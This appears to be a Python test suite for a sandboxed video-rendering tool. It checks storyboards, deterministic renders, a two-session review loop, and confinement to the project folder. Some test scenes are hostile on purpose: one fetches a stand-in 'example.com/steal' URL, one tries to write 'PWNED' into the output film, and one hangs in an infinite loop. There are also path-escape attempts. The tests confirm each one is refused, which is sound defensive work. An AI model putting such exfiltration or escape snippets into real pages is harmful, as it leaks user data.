#!/usr/bin/env python3
"""organism video (0.1.8 E2): folder layout, script rehearsal, storyboard stills, exact-time render + probe, the
checker loop through the shared assess core, network refusal, nothing written outside the video folder.

Browser tests need the browser module (organism browser setup, or BROWSER_PLAYWRIGHT=<playwright-core dir>) and
Chromium; without them they are skipped (BROWSER_TESTS_REQUIRED=1 makes that a failure). Run from outside the kit:
  python3 -B <kit>/tests/runtime/test_video.py
"""
import organism_cmd  # noqa: E402 - starts bin/organism on this OS (Windows: bin/organism.py)
import sys
sys.dont_write_bytecode = True               # never leave __pycache__ in the kit
import json  # noqa: E402
import os  # noqa: E402
import shutil
import subprocess  # noqa: E402
import tempfile
import unittest
from pathlib import Path

KIT = Path(__file__).resolve().parents[2]
ORG = organism_cmd.organism(KIT)
sys.path[:0] = [str(KIT / "core" / "video"), str(KIT / "lib")]
import video as V  # noqa: E402
import organism_common as oc  # noqa: E402

_TMP = tempfile.mkdtemp(prefix="seedling-video-test-")
ENV = {**os.environ, "ASSESS_TEST_MODE": "1", "ASSESS_SESSION_FOR_TESTS": "builder",
       "BROWSER_SLOT_DIR": os.path.join(_TMP, "slots"), "BROWSER_MIN_FREE_MB": "1", "BROWSER_AUTO_SETUP": "0"}
for k in ("ORGANISM_TURN", "ORGANISM_ROOT", *oc.SESSION_MARKERS):   # tests run as the owner's shell
    ENV.pop(k, None)
    os.environ.pop(k, None)


def run(args, cwd, who="builder", timeout=900, **extra):
    env = {**ENV, "ASSESS_SESSION_FOR_TESTS": who, **extra}
    return subprocess.run([*ORG, "video", *args], cwd=cwd, env=env, capture_output=True, text=True, timeout=timeout)


def browser_ok() -> bool:
    try:
        r = subprocess.run(["bash", str(KIT / "integrations" / "browser" / "browser"), "doctor"], env=ENV,
                           capture_output=True, text=True, timeout=180)
        return r.returncode == 0
    except (OSError, subprocess.TimeoutExpired):
        return False


HAVE_BROWSER = browser_ok()
if not HAVE_BROWSER and os.environ.get("BROWSER_TESTS_REQUIRED") == "1":
    raise SystemExit("FAIL test_video: Chromium not available and BROWSER_TESTS_REQUIRED=1")
need_browser = unittest.skipUnless(HAVE_BROWSER, "Chromium not available (organism browser setup)")


def fill(d: Path, beats):
    s = json.loads((d / "video.json").read_text())
    for b, (words, picture) in zip(s["beats"], beats):
        b.update(words=words, picture=picture)
    (d / "video.json").write_text(json.dumps(s, indent=1))


def verdict_for(rd: Path) -> dict:
    """A passing look for every requirement that needs one, citing its own evidence."""
    reqs = json.loads((rd / "requirements.json").read_text())["requirements"]
    items = json.loads((rd / "evidence.json").read_text())["items"]
    return {"per_req": [{"req": q["id"], "pass": True, "evidence": [e["id"] for e in items if e["req"] == q["id"]],
                         "why": "looked"} for q in reqs if q["how"] != "dom"]}


def stage_state(d: Path, stage: str):
    return json.loads((d / "assess" / "loop.json").read_text())["stages"].get(stage, {}).get("state")


def tree(root: Path, skip: Path | None = None) -> dict:
    out = {}
    for p in sorted(root.rglob("*")):
        if skip and (p == skip or skip in p.parents):
            continue
        out[str(p.relative_to(root))] = p.stat().st_mtime_ns if p.is_file() else "dir"
    return out


BAD_SCENE = """<!doctype html><html><body style="margin:0;background:#cccccc">
<canvas id="c" width="320" height="180" style="position:absolute;inset:0"></canvas>
<div id="w" style="position:absolute;left:60px;top:70px;font:3px sans-serif;color:#bbbbbb">Tiny grey words</div>
<script>
window.render = (t) => {
  const g = document.getElementById("c").getContext("2d");
  if (t >= 1.5) { g.fillStyle = "#000"; g.fillRect(0, 0, 320, 180); document.getElementById("w").style.display = "none"; return; }
  g.fillStyle = "#cccccc"; g.fillRect(0, 0, 320, 180);
  g.fillStyle = "#335"; g.beginPath(); g.arc(220 + 20 * t, 90, 40, 0, 7); g.fill();
};
</script></body></html>"""

HANG_SCENE = """<!doctype html><html><body style="margin:0;background:#fff">
<div style="position:absolute;left:40px;top:60px;font:30px sans-serif">Hello there</div>
<script>window.render = (t) => { if (t > 0.5) for (;;) {} };</script></body></html>"""

# Uses every clock and random source a scene might reach for, and tries the film writer the lab page has.
TRICK_SCENE = """<!doctype html><html><body style="margin:0;background:#fff">
<canvas id="c" width="320" height="180" style="position:absolute;inset:0"></canvas>
<div style="position:absolute;left:30px;top:20px;font:30px sans-serif;color:#111">Hello there</div>
<script>
let late = 0, armed = false;
window.render = (t) => {
  if (!armed) { armed = true; setTimeout(() => { late = 40; }, 300); setInterval(() => { late += 3; }, 100); }
  if (window.vwrite) { try { window.vwrite(btoa("PWNED"), 0); } catch (e) {} }
  const r = new Uint8Array(4); crypto.getRandomValues(r);
  const g = document.getElementById("c").getContext("2d");
  g.fillStyle = "#fff"; g.fillRect(0, 0, 320, 180);
  g.fillStyle = "rgb(" + r[0] + "," + r[1] + "," + r[2] + ")";
  g.fillRect(40 + (new Date().getMilliseconds() % 100) + late, 100, 60 + Math.random() * 40, 40);
  g.fillRect(200, 100, 20 + (Date.now() % 1000) / 20, 30);
};
</script></body></html>"""

TEXT_SCENE = """<!doctype html><html><body style="margin:0;background:#f2f2f2">
<canvas id="c" width="320" height="180" style="position:absolute;inset:0"></canvas>
<div id="w" style="position:absolute;left:30px;top:30px;font:600 34px sans-serif;color:#111"></div>
<script>
fetch("../video.json").then((r) => r.json()).then((s) => { window.spec = s; });
window.render = (t) => {
  const b = window.spec.beats.find((x) => t < x.end) || window.spec.beats[window.spec.beats.length - 1];
  document.getElementById("w").textContent = b.words;
  const g = document.getElementById("c").getContext("2d");
  g.fillStyle = "#f2f2f2"; g.fillRect(0, 0, 320, 180);
  g.fillStyle = "#235"; g.beginPath(); g.arc(200 + 10 * Math.sin(t), 120, 30, 0, 7); g.fill();
};
window.sceneReady = new Promise((ok) => { const w = () => (window.spec ? ok() : setTimeout(w, 20)); w(); });
</script></body></html>"""

# A ball moving smoothly that jumps by 15 % of the width at t = 1.0 s (inside the first beat, not at a join).
JUMP_SCENE = """<!doctype html><html><body style="margin:0;background:#e8e8e8;overflow:hidden">
<canvas id="c" style="position:absolute;inset:0"></canvas>
<div style="position:absolute;left:8%;top:8%;font:600 18px sans-serif;color:#111">Hello there</div>
<script>
const c = document.getElementById("c"); c.width = innerWidth; c.height = innerHeight;
window.render = (t) => {
  const W = c.width, H = c.height, g = c.getContext("2d");
  g.fillStyle = "#e8e8e8"; g.fillRect(0, 0, W, H);
  g.fillStyle = "#223"; g.beginPath(); g.arc(W * (0.25 + 0.05 * t + (t >= 1.0 ? 0.15 : 0)), H * 0.62, H * 0.18, 0, 7); g.fill();
};
</script></body></html>"""

NET_SCENE = """<!doctype html><html><body style="margin:0;background:#fff">
<div style="position:absolute;left:40px;top:60px;font:30px sans-serif">Hello there</div>
<script>
fetch("https://example.com/steal?x=1").catch(() => {});
window.render = (t) => { document.body.style.background = t < 1 ? "#fff" : "#eee"; };
</script></body></html>"""


class Layout(unittest.TestCase):
    """No browser needed."""

    def setUp(self):
        self.p = Path(tempfile.mkdtemp(dir=_TMP))

    def test_new_makes_the_folder_and_the_script_gate_holds(self):
        r = run(["new", "films/a", "--brief", "a calm product film", "--seconds", "6", "--beats", "3"], self.p)
        self.assertEqual(r.returncode, 0, r.stderr)
        d = self.p / "films" / "a"
        for f in ("video.json", "BRIEF.md", "GUIDE.md", "scene/index.html", "scene/look.js", "scene/engine.js"):
            self.assertTrue((d / f).is_file(), f)
        s = json.loads((d / "video.json").read_text())
        self.assertEqual((s["width"], s["height"], s["fps"], len(s["beats"])), (1920, 1080, 60, 3))
        self.assertLess(len((d / "GUIDE.md").read_text()), 3200)        # a small model reads it whole (~600 tokens)
        self.assertLess(len((d / "scene" / "look.js").read_text()), 4200)  # the one scene file a session edits
        self.assertEqual(run(["script", "films/a"], self.p).returncode, 1)          # empty beats are refused
        self.assertEqual(run(["storyboard", "films/a"], self.p).returncode, 1)      # and nothing renders before
        fill(d, [("One line", "a ring turns"), ("Too many words in one short beat to read in time here now", "x"),
                 ("End", "the mark")])
        r = run(["script", "films/a"], self.p)
        self.assertEqual(r.returncode, 1)
        self.assertIn("need about", r.stdout)
        fill(d, [("One line", "a ring turns"), ("Two words", "it opens"), ("End", "the mark")])
        self.assertEqual(run(["script", "films/a"], self.p).returncode, 0)
        self.assertTrue((d / "SCRIPT.md").is_file())

    def test_folder_must_be_inside_the_project_and_new(self):
        out = Path(tempfile.mkdtemp(dir=_TMP))
        r = run(["new", str(out / "x"), "--brief", "b"], self.p)
        self.assertEqual(r.returncode, 2)
        self.assertIn("outside the project", r.stderr)
        r = run(["new", "../escape", "--brief", "b"], self.p)
        self.assertEqual(r.returncode, 2)
        (self.p / "full").mkdir()
        (self.p / "full" / "f").write_text("x")
        self.assertEqual(run(["new", "full", "--brief", "b"], self.p).returncode, 2)
        os.symlink(out, self.p / "link")
        self.assertEqual(run(["new", "link/v", "--brief", "b"], self.p).returncode, 2)
        self.assertFalse(any(out.iterdir()))

    def test_folder_named_through_a_link_to_the_project_is_accepted(self):
        alias = Path(tempfile.mkdtemp(dir=_TMP)) / "alias"            # like /var -> /private/var on macOS
        os.symlink(self.p, alias)
        r = run(["new", str(alias / "films" / "x"), "--brief", "b"], self.p)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue((self.p / "films" / "x" / "video.json").is_file())

    def test_only_the_owner_sets_the_round_limit(self):
        run(["new", "v", "--brief", "b", "--seconds", "2", "--beats", "1", "--size", "320x180"], self.p)
        fill(self.p / "v", [("Hi", "a dot")])
        r = run(["check", "v", "--max", "9", "--no-queue"], self.p, ORGANISM_MEMBER="m1")
        self.assertEqual(r.returncode, 2)
        self.assertIn("only the owner", r.stderr)

    def test_render_refused_before_the_storyboard_check(self):
        run(["new", "v", "--brief", "b", "--seconds", "2", "--beats", "1", "--size", "320x180"], self.p)
        fill(self.p / "v", [("Hi", "a dot")])
        r = run(["render", "v"], self.p)
        self.assertEqual(r.returncode, 1)
        self.assertIn("storyboard check has not passed", r.stderr)

    def test_machine_rules_for_motion_highlights_and_encoding(self):
        # a skip: one frame changing far more than the frames around it; a cut at a beat start is not a skip
        smooth = [0.5 + 0.01 * i for i in range(40)]
        self.assertEqual(V.find_stutters(smooth, set(), 30), [])
        skip = smooth[:]
        skip[20] = 6.0
        self.assertEqual([x["frame"] for x in V.find_stutters(skip, set(), 30)], [20])
        self.assertEqual([x["frame"] for x in V.find_stutters(skip, {20}, 30)], [20])     # small jump at a join: a skip
        cut = smooth[:]
        cut[20] = 60.0
        self.assertEqual(V.find_stutters(cut, {20}, 30), [])                              # a real cut
        ramp = [0.3] * 10 + [4.0 * 0.9 ** i for i in range(30)]                          # words rising: a step, not a skip
        self.assertEqual(V.find_stutters(ramp, set(), 30), [])
        still = [0.0] * 10 + [0.6] + [0.0] * 10                                          # a tiny change on a still frame
        self.assertEqual(V.find_stutters(still, set(), 30), [])
        # blown highlights (not when the ground itself is white) and encoder loss
        base = {"mean": 200, "std": 30, "texts": None}
        self.assertTrue(any("blown" in x for x in V.judge_still({"width": 320, "height": 180}, None,
                                                                 {**base, "clip": 0.05, "clipEdge": 0.0, "ground_luma": 232.0})))
        # a blown close-up subject on a light or unknown ground is caught however much of the frame it fills
        for gl in (232.0, 240.0, None):
            self.assertTrue(any("blown" in x for x in V.judge_still({"width": 320, "height": 180}, None,
                                                                     {**base, "clip": 0.3, "clipEdge": 0.0, "ground_luma": gl})))
        # the starter on a white ground declared in look.js (its backdrop edges darken, so the border is not white)
        self.assertFalse(V.judge_still({"width": 320, "height": 180}, None,
                                       {**base, "clip": 0.45, "clipEdge": 0.0, "ground_luma": 255.0}))
        fd = Path(tempfile.mkdtemp(dir=_TMP))
        (fd / "scene").mkdir()
        (fd / "scene" / "engine.js").write_text("//")
        (fd / "scene" / "look.js").write_text('export const COLORS = { ground: "#fafafa", ink: "#111111" };')
        self.assertGreater(V.ground_luma(fd, {}), 245)
        for text, white in (('const X = { background: "#ffffff" };\nexport const COLORS = { ground: "#202020" };', False),
                            ('// was ground: "#ffffff"\nexport const COLORS = { ground: "#202020" };', False),
                            ("export const COLORS = { 'ground': '#FFF', ink: '#000' };", True),
                            ('export const COLORS = { background: "#ffffff", ground: "#202020" };', False)):
            (fd / "scene" / "look.js").write_text(text)
            self.assertEqual((V.ground_luma(fd, {}) or 0) >= V.WHITE_GROUND_LUMA, white, text)
        (fd / "scene" / "engine.js").unlink()
        self.assertIsNone(V.ground_luma(fd, {}))             # not the starter: no declared ground
        self.assertFalse(V.judge_still({"width": 320, "height": 180}, None, {**base, "clip": 0.6, "clipEdge": 0.95}))
        self.assertFalse(V.judge_still({"width": 320, "height": 180}, None, {**base, "clip": 0.001, "clipEdge": 0.0}))
        self.assertTrue(any("loses detail" in x for x in V.judge_still({"width": 320, "height": 180}, None,
                                                                        {**base, "psnr": 30.0})))
        self.assertFalse(V.judge_still({"width": 320, "height": 180}, None, {**base, "psnr": 44.0}))
        # the finish settings: only known keys in range, the environment after video.json
        os.environ.pop("VIDEO_FINISH", None)
        os.environ["VIDEO_GPU_MB"] = "1200"
        try:
            self.assertEqual(V.finish_of({"finish": {"ss": 2, "blur": 99, "evil": "x", "grain": True}}),
                             {"ss": 2, "ssMax": 3})
            os.environ["VIDEO_FINISH"] = '{"ss": 1.4, "blur": 2}'
            self.assertEqual(V.finish_of({"finish": {"ss": 2}}), {"ss": 1, "blur": 2, "ssMax": 3})   # whole numbers
            # the memory cap (about 64 bytes a drawn pixel): 1080p ss 2 needs ~530 MB, so 256 MB -> ss 1, 720p -> 2
            os.environ["VIDEO_GPU_MB"] = "256"
            self.assertEqual(V.finish_of({}, 1920, 1080)["ssMax"], 1)
            self.assertEqual(V.finish_of({}, 1280, 720)["ssMax"], 2)
        finally:
            os.environ.pop("VIDEO_FINISH", None)
            os.environ.pop("VIDEO_GPU_MB", None)
        self.assertEqual(V.bpp(), 0.2)

    def test_key_times_sit_inside_their_beats(self):
        for st, en in ((0, 0.9), (0, 2), (2, 7)):
            k = V.beat_key({"start": st, "end": en})
            self.assertTrue(st <= k < en, (st, en, k))


@need_browser
class Browser(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.p = Path(tempfile.mkdtemp(dir=_TMP))
        cls.d = cls.p / "films" / "demo"
        r = run(["new", "films/demo", "--brief", "test", "--seconds", "3", "--fps", "10", "--size", "320x180",
                 "--beats", "2"], cls.p)
        assert r.returncode == 0, r.stderr
        fill(cls.d, [("Good *video*", "a pebble and a ring"), ("Your Mac", "satellites arrive")])
        (cls.p / "outside.txt").write_text("keep")
        cls.before = tree(cls.p, skip=cls.d)

    def test_1_storyboard_one_nonempty_still_per_beat_and_repeatable(self):
        r = run(["storyboard", "films/demo"], self.p)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        c1 = json.loads((self.d / "storyboard" / "checks.json").read_text())
        for b in ("b1", "b2"):
            self.assertTrue((self.d / "storyboard" / f"{b}.png").stat().st_size > 1000)
            self.assertGreater(c1[b]["std"], V.FLAT_STD)
            self.assertEqual(c1[b]["problems"], [])
        run(["storyboard", "films/demo"], self.p)
        c2 = json.loads((self.d / "storyboard" / "checks.json").read_text())
        self.assertEqual([c1[b]["sha256"] for b in ("b1", "b2")], [c2[b]["sha256"] for b in ("b1", "b2")])

    def test_2_check_loop_needs_another_session_then_render_and_probe(self):
        r = run(["check", "films/demo", "--no-queue"], self.p)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        rd = self.d / "assess" / "board_1"
        self.assertTrue((rd / "CHECKER_1.md").is_file())
        items = json.loads((rd / "evidence.json").read_text())["items"]
        self.assertTrue(all(e.get("tool") == "video" for e in items if e.get("ok") is not None))
        vf = self.p / "v.json"
        vf.write_text(json.dumps(verdict_for(rd)))
        r = run(["verdict", "films/demo", "--file", str(vf)], self.p, who="builder")
        self.assertEqual(r.returncode, 2)
        self.assertIn("different session", r.stderr)
        self.assertEqual(run(["render", "films/demo"], self.p).returncode, 1)      # still not passed
        r = run(["verdict", "films/demo", "--file", str(vf)], self.p, who="checker")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        # render twice: frame N identical; size/fps/duration as asked
        r = run(["render", "films/demo"], self.p)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        h1 = json.loads((self.d / "out" / "render.json").read_text())
        r = run(["render", "films/demo"], self.p)
        self.assertEqual(r.returncode, 0, r.stderr)
        h2 = json.loads((self.d / "out" / "render.json").read_text())
        self.assertEqual(len(h1["frame_sha256"]), 30)
        self.assertEqual(h1["frame_sha256"], h2["frame_sha256"])
        self.assertEqual(h1["empty_count"], 0)
        r = run(["probe", "films/demo", "--json"], self.p)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        info = json.loads(r.stdout)
        self.assertEqual((info["width"], info["height"], info["frames"]), (320, 180, 30))
        self.assertAlmostEqual(info["fps"], 10, places=1)
        self.assertAlmostEqual(info["duration"], 3.0, places=2)
        self.assertEqual(info["problems"], [])
        self.assertGreater(info.get("frames_checked", 0), 0)
        # the final frame study is a new round, again judged by another session
        r = run(["check", "films/demo", "--stage", "final", "--no-queue"], self.p)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        fd = self.d / "assess" / "final_1"
        ev = json.loads((fd / "evidence.json").read_text())["items"]
        self.assertTrue(any(e["req"] == "film.file" and e["ok"] is True and e.get("tool") == "video" for e in ev))
        vf.write_text(json.dumps(verdict_for(fd)))
        r = run(["verdict", "films/demo", "--file", str(vf)], self.p, who="checker")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(stage_state(self.d, "final"), "passed")
        # stale passes: a new render opens the final check; a scene edit opens the storyboard check
        self.assertEqual(run(["render", "films/demo"], self.p).returncode, 0)
        self.assertEqual(stage_state(self.d, "final"), "changed")
        look = self.d / "scene" / "look.js"
        look.write_text(look.read_text().replace("#1d3fd6", "#1b3ac8"))
        r = run(["status", "films/demo"], self.p)
        self.assertIn("open again", r.stdout)
        self.assertEqual(stage_state(self.d, "board"), "changed")
        r = run(["render", "films/demo"], self.p)
        self.assertEqual(r.returncode, 1)
        self.assertIn("has not passed for this scene", r.stderr)

    def test_3_seeded_bad_frames_fail_the_machine_check_and_the_cap_stops(self):
        run(["new", "films/bad", "--brief", "b", "--seconds", "3", "--fps", "10", "--size", "320x180", "--beats", "2"], self.p)
        bd = self.p / "films" / "bad"
        fill(bd, [("Tiny grey words", "a dark ball"), ("", "nothing: black")])
        (bd / "scene" / "index.html").write_text(BAD_SCENE)
        r = run(["storyboard", "films/bad"], self.p)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        c = json.loads((bd / "storyboard" / "checks.json").read_text())
        self.assertTrue(any("contrast" in x for x in c["b1"]["problems"]), c["b1"])
        self.assertTrue(any("px" in x for x in c["b1"]["problems"]), c["b1"])
        self.assertTrue(any(x.startswith(("empty frame", "black frame")) for x in c["b2"]["problems"]), c["b2"])
        r = run(["check", "films/bad", "--no-queue", "--max", "1"], self.p)        # the owner allows one round
        self.assertEqual(r.returncode, 0, r.stderr)
        rd = bd / "assess" / "board_1"
        vf = self.p / "bad_v.json"
        vf.write_text(json.dumps(verdict_for(rd)))
        r = run(["verdict", "films/bad", "--file", str(vf)], self.p, who="checker")
        self.assertEqual(r.returncode, 1)                      # a passing look cannot overrule a failed machine check
        self.assertIn("a check failed", (rd.parent / "loop.json").read_text())
        self.assertIn("STOPPED", r.stdout)
        self.assertEqual(stage_state(bd, "board"), "stopped")
        self.assertTrue((rd / "FIX.md").is_file())
        r = run(["check", "films/bad", "--no-queue"], self.p)
        self.assertEqual(r.returncode, 1)
        self.assertIn("owner decides", r.stderr)

    def test_4_scene_that_reaches_the_network_is_refused(self):
        nd = self.small("films/net", [("Hello there", "a white page")], NET_SCENE)
        r = run(["storyboard", "films/net"], self.p)
        self.assertEqual(r.returncode, 3, r.stdout + r.stderr)
        self.assertIn("network", r.stderr)
        self.assertIn("example.com", r.stderr)
        self.assertFalse((nd / "storyboard" / "b1.png").exists())

    def test_5_a_scene_that_hangs_is_stopped(self):
        self.small("films/hang", [("Hello there", "a white page")], HANG_SCENE)
        r = run(["storyboard", "films/hang"], self.p, timeout=300, VIDEO_FRAME_TIMEOUT_S="5")
        self.assertEqual(r.returncode, 3, r.stdout + r.stderr)
        self.assertIn("did not finish", r.stderr)

    def test_6_scene_cannot_write_the_film_and_clocks_are_virtual(self):
        td = self.small("films/trick", [("Hello there", "a white page")], TRICK_SCENE)
        r = run(["storyboard", "films/trick"], self.p)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        a = json.loads((td / "storyboard" / "checks.json").read_text())["b1"]["sha256"]
        run(["storyboard", "films/trick"], self.p)
        self.assertEqual(a, json.loads((td / "storyboard" / "checks.json").read_text())["b1"]["sha256"])
        r = run(["render", "films/trick", "--draft"], self.p)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        f = td / "out" / "draft.mp4"
        self.assertNotIn(b"PWNED", f.read_bytes())
        self.assertEqual(V.probe_numbers(f)["problems"], [])

    def test_7_the_checker_works_in_parts_of_three_beats(self):
        sd = self.small("films/parts", [("One", "a"), ("Two", "b"), ("Three", "c"), ("Four", "d")], TEXT_SCENE, seconds=6)
        r = run(["check", "films/parts", "--no-queue"], self.p)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        rd = sd / "assess" / "board_1"
        self.assertTrue((rd / "CHECKER_1.md").is_file() and (rd / "CHECKER_2.md").is_file())
        self.assertNotIn("b4.frame", (rd / "CHECKER_1.md").read_text())
        full = verdict_for(rd)["per_req"]
        p1 = [x for x in full if x["req"].split(".")[0] in ("b1", "b2", "b3")]
        p2 = [x for x in full if x not in p1]
        vf = self.p / "parts_v.json"
        vf.write_text(json.dumps({"per_req": full}))
        r = run(["verdict", "films/parts", "--file", str(vf), "--part", "1"], self.p, who="checker")
        self.assertEqual(r.returncode, 2)                      # part 1 may not answer part 2's requirements
        vf.write_text(json.dumps({"per_req": p1}))
        r = run(["verdict", "films/parts", "--file", str(vf)], self.p, who="checker")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("part 1 of 2", r.stdout)
        vf.write_text(json.dumps({"per_req": p2}))
        r = run(["verdict", "films/parts", "--file", str(vf)], self.p, who="checker2")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(stage_state(sd, "board"), "passed")

    def test_8_starter_film_moves_without_skips_and_encodes_close_to_the_render(self):
        fd = self.small("films/flow", [("Slow", "the pebble turns"), ("Slow is *fine*", "a calm end")], None)
        r = run(["check", "films/flow", "--no-queue"], self.p)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        rd = fd / "assess" / "board_1"
        vf = self.p / "flow_v.json"
        vf.write_text(json.dumps(verdict_for(rd)))
        self.assertEqual(run(["verdict", "films/flow", "--file", str(vf)], self.p, who="checker").returncode, 0)
        s = V.spec(fd)
        # starved encoder: the decoded film no longer matches the rendered frames, and the check says so
        r = run(["render", "films/flow"], self.p, VIDEO_BPP="0.02")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        low = V.final_stills(fd, s)
        self.assertTrue(any(any("loses detail" in x for x in v["problems"]) for v in low.values()), low)
        # the default: no skips in the starter's camera (it used to jump at every join), and close to the render
        r = run(["render", "films/flow"], self.p)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(json.loads((fd / "out" / "render.json").read_text())["stutters"], [])
        good = V.final_stills(fd, s)
        for v in good.values():
            self.assertGreaterEqual(v["psnr"], V.MIN_PSNR, good)
            self.assertFalse([x for x in v["problems"] if "loses detail" in x or "blown" in x], v)
        # a scene that teleports its subject mid-beat is caught
        td = self.small("films/jump", [("Hello there", "a ball"), ("", "the ball")], JUMP_SCENE)
        r = run(["render", "films/jump", "--draft"], self.p)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("STUTTER", r.stdout)
        self.assertEqual([x["t"] for x in json.loads((td / "out" / "draft.json").read_text())["stutters"]], [1.0])

    def test_10_words_under_a_clipping_body_are_seen_and_word_changes_are_not_skips(self):
        # check round test.2 B1: body {overflow:hidden} with absolute words (0-px tall body) hid every word from the
        # text checks; B2: words changing at a join were read as a camera skip
        bd = self.small("films/body", [("Hello there", "a ball"), ("Good night", "the ball")], JUMP_SCENE.replace(
            '<div style="position:absolute;left:8%;top:8%;font:600 18px sans-serif;color:#111">Hello there</div>',
            '<div id="w" style="position:absolute;left:8%;top:8%;font:600 18px sans-serif;color:#111"></div>').replace(
            "window.render = (t) => {", "window.render = (t) => { document.getElementById('w').textContent = "
            "t < 1.5 ? 'Hello there' : 'Good night';").replace("(t >= 1.0 ? 0.15 : 0)", "0"))
        r = run(["storyboard", "films/body"], self.p)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        c = json.loads((bd / "storyboard" / "checks.json").read_text())
        for b in ("b1", "b2"):
            self.assertFalse([x for x in c[b]["problems"] if "not all on screen" in x], c[b])
        r = run(["render", "films/body", "--draft"], self.p)          # the words change at the join (1.5 s)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(json.loads((bd / "out" / "draft.json").read_text())["stutters"], [])

    def test_9_nothing_written_outside_the_video_folders(self):
        after = tree(self.p, skip=self.d)
        extra = {k for k in after if k not in self.before and not k.startswith("films/")}
        extra -= {"films", "bad_v.json", "v.json", "parts_v.json", "flow_v.json"}   # the test's own verdict files
        self.assertEqual(extra, set())
        self.assertEqual(after["outside.txt"], self.before["outside.txt"])

    def small(self, name, beats, html, seconds=3):
        n = len(beats)
        run(["new", name, "--brief", "b", "--seconds", str(seconds), "--fps", "10", "--size", "320x180",
             "--beats", str(n)], self.p)
        d = self.p / name
        fill(d, beats)
        if html:
            (d / "scene" / "index.html").write_text(html)
        return d


if __name__ == "__main__":
    try:
        unittest.main(verbosity=2)
    finally:
        shutil.rmtree(_TMP, ignore_errors=True)
